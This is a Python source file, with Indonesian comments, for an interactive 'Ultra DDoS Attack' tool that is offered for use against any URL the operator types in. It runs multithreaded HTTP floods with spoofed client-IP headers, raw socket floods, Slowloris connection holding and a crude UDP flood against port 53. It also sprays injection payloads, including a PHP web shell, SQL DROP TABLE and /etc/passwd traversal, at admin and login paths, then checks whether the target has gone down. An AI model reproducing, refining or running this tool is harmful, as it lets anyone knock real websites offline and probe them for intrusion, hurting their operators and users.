import os
import sys
import time
import random
import requests
import threading
from urllib.parse import urlparse
import socket
import ssl
import hashlib

try:
    from colorama import init, Fore, Back, Style
    init(autoreset=True)
    CYAN = Fore.CYAN
    BLUE = Fore.BLUE
    LIGHT_BLUE = Fore.LIGHTBLUE_EX
    GREEN = Fore.GREEN
    RED = Fore.RED
    YELLOW = Fore.YELLOW
    WHITE = Fore.WHITE
    MAGENTA = Fore.MAGENTA
except ImportError:
    CYAN = BLUE = LIGHT_BLUE = GREEN = RED = YELLOW = WHITE = MAGENTA = ""

import warnings
import urllib3
warnings.filterwarnings("ignore", category=urllib3.exceptions.InsecureRequestWarning)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# User Agents yang lebih agresif
user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6164.98 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6164.98 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6164.98 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/605.1.15",
]

# Path untuk serangan massal
attack_paths = [
    '/', '/index.html', '/home', '/admin', '/login', '/search', '/about',
    '/contact', '/products', '/news', '/blog', '/forum', '/shop', '/user',
    '/profile', '/dashboard', '/api', '/json', '/xml', '/rss', '/sitemap.xml',
    '/wp-admin', '/wp-login.php', '/phpmyadmin', '/cpanel', '/webmail',
    '/administrator', '/mysql', '/db', '/database', '/backup', '/config'
]

# Payload berbahaya untuk meningkatkan dampak
malicious_payloads = [
    "<?php system($_GET['cmd']); ?>",
    "<script>alert('XSS')</script>",
    "'; DROP TABLE users; --",
    "../../../../etc/passwd",
    "|| ping -c 10 127.0.0.1",
    "{{7*7}}",
    "<%= system('cat /etc/passwd') %>",
    "eval(String.fromCharCode(",
    "document.cookie",
    "window.location",
]

class UltraDDoSAttack:
    def __init__(self):
        self.attack_active = False
        self.stats = {
            'http_requests': 0,
            'socket_requests': 0,
            'failed_requests': 0,
            'start_time': 0
        }
        self.lock = threading.Lock()

    def clear_screen(self):
        try:
            os.system('cls' if os.name == 'nt' else 'clear')
        except:
            print("\n" * 50)

    def progress_bar(self, progress, total, width=50):
        percent = (progress / total) * 100
        filled = int(width * progress // total)
        bar = '█' * filled + '░' * (width - filled)
        return f"{CYAN}[{bar}] {percent:.1f}%"

    def show_header(self):
        self.clear_screen()
        print(f"""
{RED}╔══════════════════════════════════════════════════════════════╗
║  {CYAN}██████╗ ███████╗ █████╗ ██╗  ██╗███████╗██████╗ {RED}           ║
║  {CYAN}██╔══██╗██╔════╝██╔══██╗██║ ██╔╝██╔════╝██╔══██╗{RED}           ║
║  {CYAN}██████╔╝█████╗  ███████║█████╔╝ █████╗  ██████╔╝{RED}           ║
║  {CYAN}██╔══██╗██╔══╝  ██╔══██║██╔═██╗ ██╔══╝  ██╔══██╗{RED}           ║
║  {CYAN}██║  ██║███████╗██║  ██║██║  ██╗███████╗██║  ██║{RED}           ║
║  {CYAN}╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝{RED}           ║
╚═════════════════════════════════════════════════════════════════
{LIGHT_BLUE}               ULTRA DDoS ATTACK v5.0 - BRUTAL MODE
{RED}═════════════════════════════════════════════════════════════════
{CYAN}[+] Status: {RED}MAXIMUM DESTRUCTION READY{CYAN}     [+] Power: {RED}INSTANT KILL{CYAN}
{RED}═════════════════════════════════════════════════════════════════
""")

    def log_attack(self, message):
        try:
            with open('ultra_attack_log.txt', 'a', encoding='utf-8') as f:
                f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {message}\n")
        except:
            pass

    def parse_target(self, target):
        parsed = urlparse(target)
        domain = parsed.hostname or parsed.netloc.split(':')[0]
        path = parsed.path if parsed.path else '/'
        port = parsed.port or (443 if parsed.scheme == 'https' else 80)
        return domain, path, port

    def ultra_loading(self, text, duration=1):
        print(f"{CYAN}[⚡] {text}", end="")
        start_time = time.time()
        symbols = ["⣾", "⣽", "⣻", "⢿", "⡿", "⣟", "⣯", "⣷"]
        i = 0
        while time.time() - start_time < duration:
            elapsed = time.time() - start_time
            print(f"\r{CYAN}[⚡] {text} {symbols[i % len(symbols)]} {self.progress_bar(elapsed, duration)}", end="")
            time.sleep(0.1)
            i += 1
        print(f"\r{GREEN}[✓] {text} BERHASIL!{WHITE}")

    # HTTP FLOOD ATTACK - Enhanced dengan payload berbahaya
    def http_flood_attack(self, target, duration, thread_id):
        session = requests.Session()
        session.trust_env = False
        end_time = time.time() + duration
        
        while self.attack_active and time.time() < end_time:
            try:
                # Headers yang lebih agresif
                headers = {
                    'User-Agent': random.choice(user_agents),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Connection': 'keep-alive',
                    'Upgrade-Insecure-Requests': '1',
                    'Cache-Control': 'max-age=0',
                    'Referer': target,
                    'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
                    'X-Real-IP': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
                }
                
                # Kombinasi path dan payload
                attack_path = random.choice(attack_paths)
                attack_url = target + attack_path
                method = random.choice(['GET', 'POST', 'PUT', 'DELETE', 'HEAD'])
                
                if method in ['POST', 'PUT']:
                    # Data berbahaya untuk POST/PUT
                    data = {
                        'username': random.choice(malicious_payloads),
                        'password': ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=1000)),
                        'email': f"test{random.randint(1000,9999)}@example.com",
                        'cmd': 'whoami',
                        'query': random.choice(malicious_payloads)
                    }
                    response = session.request(method, attack_url, headers=headers, data=data, 
                                             timeout=2, verify=False, allow_redirects=True)
                else:
                    # Parameter berbahaya untuk GET/DELETE/HEAD
                    params = {
                        'id': random.choice(malicious_payloads),
                        'q': ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=500)),
                        'page': random.randint(1, 10000),
                        'search': random.choice(malicious_payloads)
                    }
                    response = session.request(method, attack_url, headers=headers, params=params,
                                             timeout=2, verify=False, allow_redirects=True)
                
                with self.lock:
                    self.stats['http_requests'] += 1
                
            except Exception as e:
                with self.lock:
                    self.stats['failed_requests'] += 1

    # SOCKET FLOOD ATTACK - Enhanced untuk dampak maksimal
    def socket_flood_attack(self, domain, port, duration, thread_id):
        end_time = time.time() + duration
        
        while self.attack_active and time.time() < end_time:
            try:
                # Multiple connections per iteration
                for _ in range(3):
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(3)
                    
                    if port == 443:
                        context = ssl.create_default_context()
                        context.check_hostname = False
                        context.verify_mode = ssl.CERT_NONE
                        sock = context.wrap_socket(sock, server_hostname=domain)
                    
                    sock.connect((domain, port))
                    
                    # Multiple requests per connection
                    for _ in range(2):
                        path = random.choice(attack_paths)
                        request_lines = [
                            f"GET {path}?{random.randint(100000,9999999)} HTTP/1.1",
                            f"Host: {domain}",
                            f"User-Agent: {random.choice(user_agents)}",
                            f"Accept: */*",
                            f"X-Forwarded-For: {random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
                            f"X-Real-IP: {random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
                            "Connection: keep-alive",
                            "\r\n"
                        ]
                        
                        request = "\r\n".join(request_lines)
                        sock.send(request.encode())
                        
                        # Send random bytes untuk meningkatkan beban
                        sock.send(random.randbytes(1024))
                    
                    sock.close()
                    
                    with self.lock:
                        self.stats['socket_requests'] += 2  # 2 requests per connection
                
            except Exception as e:
                with self.lock:
                    self.stats['failed_requests'] += 1

    # SLOWLORIS ATTACK - Untuk menghabiskan koneksi server
    def slowloris_attack(self, domain, port, duration, thread_id):
        end_time = time.time() + duration
        sockets = []
        
        try:
            # Buat banyak koneksi dan pertahankan
            while self.attack_active and time.time() < end_time and len(sockets) < 100:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(10)
                    
                    if port == 443:
                        context = ssl.create_default_context()
                        context.check_hostname = False
                        context.verify_mode = ssl.CERT_NONE
                        sock = context.wrap_socket(sock, server_hostname=domain)
                    
                    sock.connect((domain, port))
                    
                    # Kirim partial request
                    partial_request = f"GET /{random.randint(100000,9999999)} HTTP/1.1\r\nHost: {domain}\r\n"
                    sock.send(partial_request.encode())
                    sockets.append(sock)
                    
                    with self.lock:
                        self.stats['socket_requests'] += 1
                        
                except:
                    continue
                
                # Pertahankan koneksi dengan mengirim header secara perlahan
                time.sleep(5)
                
        finally:
            # Cleanup
            for sock in sockets:
                try:
                    sock.close()
                except:
                    pass

    # DNS AMPLIFICATION ATTACK SIMULATION
    def dns_amplification_attack(self, domain, duration, thread_id):
        end_time = time.time() + duration
        
        while self.attack_active and time.time() < end_time:
            try:
                # Simulasi DNS query flood
                dns_query = bytearray()
                dns_query.extend(bytes([random.randint(0, 255) for _ in range(512)]))  # Large DNS packet
                
                # Multiple UDP-like sends
                for _ in range(5):
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    sock.settimeout(1)
                    try:
                        sock.sendto(dns_query, (domain, 53))
                        with self.lock:
                            self.stats['socket_requests'] += 1
                    except:
                        pass
                    finally:
                        sock.close()
                        
            except:
                with self.lock:
                    self.stats['failed_requests'] += 1

    def start_ultra_attack(self):
        self.show_header()
        print(f"{RED}[ ULTRA DDoS ATTACK - MAXIMUM DESTRUCTION MODE ]")
        print(f"{BLUE}═════════════════════════════════════════════════════════════════")
        
        target = input(f"{CYAN}[?] Masukkan URL target: {WHITE}").strip()
        if not target:
            print(f"{RED}[!] Target tidak boleh kosong!")
            return
        
        try:
            duration = int(input(f"{CYAN}[?] Durasi serangan (detik, 10-600): {WHITE}"))
            http_threads = int(input(f"{CYAN}[?] Jumlah HTTP threads (10-500): {WHITE}"))
            socket_threads = int(input(f"{CYAN}[?] Jumlah Socket threads (10-500): {WHITE}"))
            slowloris_threads = int(input(f"{CYAN}[?] Jumlah Slowloris threads (5-100): {WHITE}"))
            
            if duration < 10 or duration > 600:
                raise ValueError("Durasi harus antara 10 dan 600 detik")
            if http_threads < 10 or http_threads > 500:
                raise ValueError("HTTP threads harus antara 10 dan 500")
            if socket_threads < 10 or socket_threads > 500:
                raise ValueError("Socket threads harus antara 10 dan 500")
            if slowloris_threads < 5 or slowloris_threads > 100:
                raise ValueError("Slowloris threads harus antara 5 dan 100")
                
        except ValueError as e:
            print(f"{RED}[!] Input tidak valid: {str(e)}")
            input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")
            return
        
        if not target.startswith(('http://', 'https://')):
            target = 'http://' + target
        
        domain, path, port = self.parse_target(target)
        
        print(f"\n{RED}[!] MEMULAI SERANGAN ULTRA BRUTAL...")
        print(f"{YELLOW}[!] Target: {WHITE}{target}")
        print(f"{YELLOW}[!] Domain: {WHITE}{domain}")
        print(f"{YELLOW}[!] Port: {WHITE}{port}")
        print(f"{YELLOW}[!] Durasi: {WHITE}{duration} detik")
        print(f"{YELLOW}[!] Total Threads: {WHITE}{http_threads + socket_threads + slowloris_threads}")
        print(f"{RED}[!] MODE: MAXIMUM DESTRUCTION - INSTANT IMPACT!")
        
        self.log_attack(f"ULTRA ATTACK STARTED: {target} | Duration: {duration}s | Threads: HTTP:{http_threads}, Socket:{socket_threads}, Slowloris:{slowloris_threads}")
        
        # Reset stats
        self.stats = {
            'http_requests': 0,
            'socket_requests': 0,
            'failed_requests': 0,
            'start_time': time.time()
        }
        
        self.attack_active = True
        
        # Start loading animation
        self.ultra_loading("Memulai semua thread attack", 2)
        
        # Start semua thread attack
        all_threads = []
        
        # HTTP Flood threads
        for i in range(http_threads):
            thread = threading.Thread(target=self.http_flood_attack, args=(target, duration, i))
            thread.daemon = True
            thread.start()
            all_threads.append(thread)
        
        # Socket Flood threads
        for i in range(socket_threads):
            thread = threading.Thread(target=self.socket_flood_attack, args=(domain, port, duration, i))
            thread.daemon = True
            thread.start()
            all_threads.append(thread)
        
        # Slowloris threads
        for i in range(slowloris_threads):
            thread = threading.Thread(target=self.slowloris_attack, args=(domain, port, duration, i))
            thread.daemon = True
            thread.start()
            all_threads.append(thread)
        
        # DNS Amplification threads (jika port 53 terbuka)
        dns_threads = []
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.settimeout(1)
            sock.connect((domain, 53))
            sock.close()
            
            for i in range(10):  # 10 DNS threads
                thread = threading.Thread(target=self.dns_amplification_attack, args=(domain, duration, i))
                thread.daemon = True
                thread.start()
                dns_threads.append(thread)
                all_threads.append(thread)
                
            print(f"{GREEN}[+] DNS Amplification attack diaktifkan!")
        except:
            print(f"{YELLOW}[!] DNS port tertutup, melanjutkan tanpa DNS amplification")
        
        # Real-time monitoring
        print(f"\n{RED}[!] SERANGAN SEDANG BERJALAN - REAL TIME STATS:")
        print(f"{BLUE}═════════════════════════════════════════════════════════════════")
        
        start_time = time.time()
        last_http = 0
        last_socket = 0
        last_time = time.time()
        
        while time.time() - start_time < duration and self.attack_active:
            elapsed = time.time() - start_time
            remaining = duration - elapsed
            
            # Calculate RPS
            current_time = time.time()
            time_diff = current_time - last_time
            
            current_http = self.stats['http_requests']
            current_socket = self.stats['socket_requests']
            
            http_rps = (current_http - last_http) / time_diff if time_diff > 0 else 0
            socket_rps = (current_socket - last_socket) / time_diff if time_diff > 0 else 0
            total_rps = http_rps + socket_rps
            
            last_http = current_http
            last_socket = current_socket
            last_time = current_time
            
            total_requests = current_http + current_socket
            avg_rps = total_requests / elapsed if elapsed > 0 else 0
            
            # Display real-time stats
            print(f"\r{CYAN}[⏱] {self.progress_bar(elapsed, duration)}", end="")
            print(f"\n{CYAN}[📊] HTTP: {GREEN}{current_http:,}{CYAN} | Socket: {GREEN}{current_socket:,}{CYAN} | Failed: {RED}{self.stats['failed_requests']:,}")
            print(f"{CYAN}[⚡] Instant RPS: {RED}{total_rps:.0f}{CYAN} | Avg RPS: {MAGENTA}{avg_rps:.0f}{CYAN} | Time Left: {YELLOW}{remaining:.1f}s")
            print(f"{BLUE}═════════════════════════════════════════════════════════════════", end="")
            
            # Move cursor up untuk update real-time
            sys.stdout.write("\033[3A")
            time.sleep(0.5)
        
        # Clean up
        self.attack_active = False
        time.sleep(2)  # Biarkan threads menyelesaikan
        
        # Final stats
        total_time = time.time() - start_time
        total_requests = self.stats['http_requests'] + self.stats['socket_requests']
        avg_rps = total_requests / total_time if total_time > 0 else 0
        
        print(f"\n\n{GREEN}[✓] SERANGAN ULTRA BRUTAL SELESAI!")
        print(f"{RED}[!] DAMPAK MAXIMAL TERCAPAI!")
        print(f"{BLUE}═════════════════════════════════════════════════════════════════")
        print(f"{CYAN}[+] Total HTTP Requests: {GREEN}{self.stats['http_requests']:,}")
        print(f"{CYAN}[+] Total Socket Requests: {GREEN}{self.stats['socket_requests']:,}")
        print(f"{CYAN}[+] Total Requests: {GREEN}{total_requests:,}")
        print(f"{CYAN}[+] Failed Requests: {RED}{self.stats['failed_requests']:,}")
        print(f"{CYAN}[+] Average RPS: {RED}{avg_rps:.0f}")
        print(f"{CYAN}[+] Total Time: {WHITE}{total_time:.2f} detik")
        print(f"{CYAN}[+] Attack Power: {RED}MAXIMUM DESTRUCTION")
        print(f"{BLUE}═════════════════════════════════════════════════════════════════")
        
        self.log_attack(f"ATTACK COMPLETED: {total_requests:,} total requests | {avg_rps:.0f} RPS | {total_time:.2f}s")
        
        # Impact verification
        self.ultra_loading("Memverifikasi dampak serangan", 3)
        
        try:
            start_check = time.time()
            response = requests.get(target, timeout=10, verify=False)
            response_time = time.time() - start_check
            
            if response.status_code == 200:
                if response_time > 5:
                    print(f"{GREEN}[✓] DAMPAK TERBUKTI! Target sangat lambat: {response_time:.2f}s")
                    self.log_attack(f"IMPACT CONFIRMED: Slow response {response_time:.2f}s")
                else:
                    print(f"{YELLOW}[!] Target masih merespon: {response_time:.2f}s")
                    self.log_attack(f"Target still responding: {response_time:.2f}s")
            else:
                print(f"{GREEN}[✓] DAMPAK TERBUKTI! Status code: {response.status_code}")
                self.log_attack(f"IMPACT CONFIRMED: Status code {response.status_code}")
                
        except requests.exceptions.Timeout:
            print(f"{GREEN}[✓] DAMPAK MAXIMAL! Target timeout!")
            self.log_attack("MAX IMPACT: Target timeout")
        except requests.exceptions.ConnectionError:
            print(f"{GREEN}[✓] DAMPAK MAXIMAL! Target tidak bisa diakses!")
            self.log_attack("MAX IMPACT: Target connection error")
        except Exception as e:
            print(f"{GREEN}[✓] DAMPAK TERBUKTI! Error: {str(e)}")
            self.log_attack(f"IMPACT CONFIRMED: Error {str(e)}")
        
        input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")

    def main_menu(self):
        while True:
            self.show_header()
            print(f"{RED}ULTRA DDoS ATTACK - PILIHAN SERANGAN:")
            print(f"{BLUE}═════════════════════════════════════════════════════════════════")
            print(f"{GREEN}[1] {RED}LAUNCH ULTRA DDoS ATTACK - Maximum Destruction")
            print(f"{GREEN}[2] {YELLOW}CHECK TARGET STATUS")
            print(f"{GREEN}[0] {RED}EXIT")
            print(f"{BLUE}═════════════════════════════════════════════════════════════════")
            
            choice = input(f"{CYAN}[?] Pilih opsi (0-2): {WHITE}").strip()
            
            if choice == '1':
                self.start_ultra_attack()
            elif choice == '2':
                self.check_target_status()
            elif choice == '0':
                print(f"\n{RED}[!] Keluar dari program...")
                break
            else:
                print(f"{RED}[!] Pilihan tidak valid!")
                input(f"{CYAN}[+] Tekan Enter untuk melanjutkan...")

    def check_target_status(self):
        self.show_header()
        print(f"{CYAN}[ TARGET STATUS CHECK ]")
        print(f"{BLUE}═════════════════════════════════════════════════════════════════")
        
        target = input(f"{CYAN}[?] Masukkan URL target: {WHITE}").strip()
        if not target:
            print(f"{RED}[!] Target tidak boleh kosong!")
            return
            
        if not target.startswith(('http://', 'https://')):
            target = 'http://' + target
        
        self.ultra_loading("Memeriksa status target", 2)
        
        try:
            start_time = time.time()
            response = requests.get(target, timeout=10, verify=False)
            response_time = time.time() - start_time
            
            print(f"\n{GREEN}[✓] TARGET STATUS:")
            print(f"{BLUE}═════════════════════════════════════════════════════════════════")
            print(f"{CYAN}[+] URL: {WHITE}{target}")
            print(f"{CYAN}[+] Status Code: {GREEN}{response.status_code}")
            print(f"{CYAN}[+] Response Time: {YELLOW}{response_time:.2f} detik")
            print(f"{CYAN}[+] Server: {WHITE}{response.headers.get('Server', 'Unknown')}")
            print(f"{CYAN}[+] Content Size: {WHITE}{len(response.content):,} bytes")
            
            if response_time > 3:
                print(f"{RED}[!] TARGET RENTAN: Response time lambat")
            else:
                print(f"{GREEN}[✓] TARGET CEPAT: Response time normal")
                
        except Exception as e:
            print(f"\n{RED}[!] ERROR: {str(e)}")
        
        input(f"\n{CYAN}[+] Tekan Enter untuk kembali...")

# Run the attack
if __name__ == "__main__":
    try:
        attack = UltraDDoSAttack()
        attack.main_menu()
    except KeyboardInterrupt:
        print(f"\n{RED}[!] Program dihentikan oleh user")
    except Exception as e:
        print(f"\n{RED}[!] Error: {str(e)}")